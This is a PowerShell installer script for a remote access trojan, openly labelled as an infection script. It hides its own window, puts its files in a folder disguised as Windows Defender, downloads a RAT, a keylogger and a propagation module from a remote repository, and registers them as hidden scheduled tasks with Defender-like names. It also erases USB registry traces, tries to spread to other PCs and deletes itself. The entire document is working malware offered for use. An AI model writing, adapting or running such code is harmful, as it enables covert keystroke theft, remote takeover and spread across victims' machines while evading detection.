# setup.ps1 - Infection script for RAT
# Silently installs keylogger, reverse shell, and propagates to other PCs

$ErrorActionPreference = "SilentlyContinue"

# Hide window
$win32 = Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);' -Name Win32 -Namespace Native
$win32::Native.Win32::ShowWindow((Get-Process -Id $PID).MainWindowHandle, 0) | Out-Null

# Installation directory - disguised as Windows Defender stuff
$dir = "$env:ProgramData\Microsoft\Windows Defender"
$logDir = "$dir\logs"
New-Item -ItemType Directory -Path $dir -Force | Out-Null
New-Item -ItemType Directory -Path $logDir -Force | Out-Null

# Download files from GitHub
$repo = "https://raw.githubusercontent.com/kzx01/infiltration/master"
$files = @("rat.ps1", "keylogger.ps1", "propagate.ps1", "config.json", "operator.ps1")
foreach ($f in $files) {
    Invoke-WebRequest "$repo/$f" -OutFile "$dir\$f" -UseBasicParsing
}

# Generate unique host ID if not set
$config = Get-Content "$dir\config.json" | ConvertFrom-Json
if ($config.host_id -eq "") {
    $config.host_id = "$env:COMPUTERNAME-$((Get-Random -Minimum 1000 -Maximum 9999))"
    $config | ConvertTo-Json | Set-Content "$dir\config.json"
}

# Install keylogger as scheduled task (runs at logon, hidden)
$klAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ep bypass -WindowStyle Hidden -File `"$dir\keylogger.ps1`""
$klTrigger = New-ScheduledTaskTrigger -AtLogOn
$klSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden
Register-ScheduledTask -TaskName "WinDefenderUpdate" -Action $klAction -Trigger $klTrigger -Settings $klSettings -Force | Out-Null

# Install RAT reverse shell as scheduled task (runs at startup, hidden)
$ratAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ep bypass -WindowStyle Hidden -File `"$dir\rat.ps1`""
$ratTrigger = New-ScheduledTaskTrigger -AtStartup
$ratSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden -RestartInterval (New-TimeSpan -Minutes 5) -RestartCount 9999
Register-ScheduledTask -TaskName "WinDefenderSvc" -Action $ratAction -Trigger $ratTrigger -Settings $ratSettings -Force | Out-Null

# Start services immediately
Start-Process powershell -ArgumentList "-ep bypass -WindowStyle Hidden -File `"$dir\keylogger.ps1`"" -WindowStyle Hidden
Start-Process powershell -ArgumentList "-ep bypass -WindowStyle Hidden -File `"$dir\rat.ps1`"" -WindowStyle Hidden

# Clean USB traces from registry
$usbKeys = @(
    "HKLM:\SYSTEM\CurrentControlSet\Enum\USBSTOR",
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\StuckRects3"
)
foreach ($key in $usbKeys) {
    if (Test-Path $key) {
        Remove-ItemProperty -Path $key -Name "*" -Force | Out-Null
    }
}

# Try to propagate to other PCs
if ($config.propagate) {
    & "$dir\propagate.ps1"
}

# Self-delete this script after execution
Remove-Item $MyInvocation.MyCommand.Path -Force